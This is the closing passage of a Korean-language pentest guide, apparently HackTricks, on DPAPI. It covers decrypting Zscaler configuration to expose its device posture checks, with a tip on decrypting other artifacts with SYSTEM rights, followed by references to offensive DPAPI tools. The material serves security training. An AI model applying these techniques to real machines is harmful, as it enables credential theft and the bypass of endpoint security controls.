Console.WriteLine(Encoding.UTF8.GetString(clear));
```

복호화하면 모든 **장치 상태 검사**와 예상 값을 포함한 전체 JSON 구성이 출력됩니다. 이는 클라이언트 측 우회 공격을 시도할 때 매우 유용한 정보입니다.

> 팁: 다른 암호화된 아티팩트(`*.mtt`, `*.mtp`, `*.mtc`, `*.ztc`)는 엔트로피(`16`개의 0 바이트) **없이** DPAPI로 보호됩니다. 따라서 SYSTEM 권한을 획득하면 `ProtectedData.Unprotect`를 사용해 바로 복호화할 수 있습니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Synacktiv – 제로 트러스트를 신뢰해도 될까요? Zscaler 상태 검사 우회하기](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [2] [DPAPI 비밀값. DPAPI의 보안 분석 및 데이터 복구](https://www.passcape.com/index.php?section=docsys&cmd=details&id=28#13)
- [3] [Mimikatz와 C++를 사용해 DPAPI 암호화 비밀값 읽기](https://www.ired.team/offensive-security/credential-access-and-credential-dumping/reading-dpapi-encrypted-secrets-with-mimikatz-and-c++#using-dpapis-to-encrypt-decrypt-data-in-c)
- [4] [CVE-2023-36004 - Windows DPAPI(Data Protection Application Programming Interface) 스푸핑 취약성](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2023-36004)
- [5] [Windows에서 Chrome 쿠키 보안 강화하기](https://security.googleblog.com/2024/07/improving-security-of-chrome-cookies-on.html)
- [6] [EntropyCapture: DPAPI 선택적 엔트로피 간편 추출](https://specterops.io/blog/2022/05/18/entropycapture-simple-extraction-of-dpapi-optional-entropy/)
- [7] [hashcat v6.2.6 릴리스 노트](https://github.com/Hashcat/Hashcat/releases/tag/v6.2.6)
- [8] [DPAPISnoop – GitHub 저장소](https://github.com/Leftp/DPAPISnoop)
- [9] [DonPAPI 2.0.1 – PyPI 프로젝트 페이지](https://pypi.org/project/donpapi/2.0.0/)
- [10] [Impacket의 dpapi.py](https://github.com/fortra/impacket)
- [11] [HTB Puppy: AD ACL 악용, KeePassXC Argon2 크래킹, DPAPI 복호화를 통한 DC 관리자 권한 획득](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [12] [GhostPack SharpDPAPI/SharpChrome – 사용법 및 옵션](https://github.com/GhostPack/SharpDPAPI)
- [13] [CyberStrikeAI의 실제 사례: 조직을 대상으로 한 현실 공격에서의 AI 활용](https://securelist.com/tr/cyberstrikeai-attacks/121715)
- [14] [Microsoft Learn - 암호화된 보고서 서버 데이터 저장](https://learn.microsoft.com/en-us/sql/reporting-services/install-windows/ssrs-encryption-keys-store-encrypted-report-server-data?view=sql-server-ver16)
- [15] [Microsoft Learn - RSReportServer.config 구성 파일](https://learn.microsoft.com/en-us/sql/reporting-services/report-server/rsreportserver-config-configuration-file?view=sql-server-ver17)

{{#include ../../banners/hacktricks-training.md}}
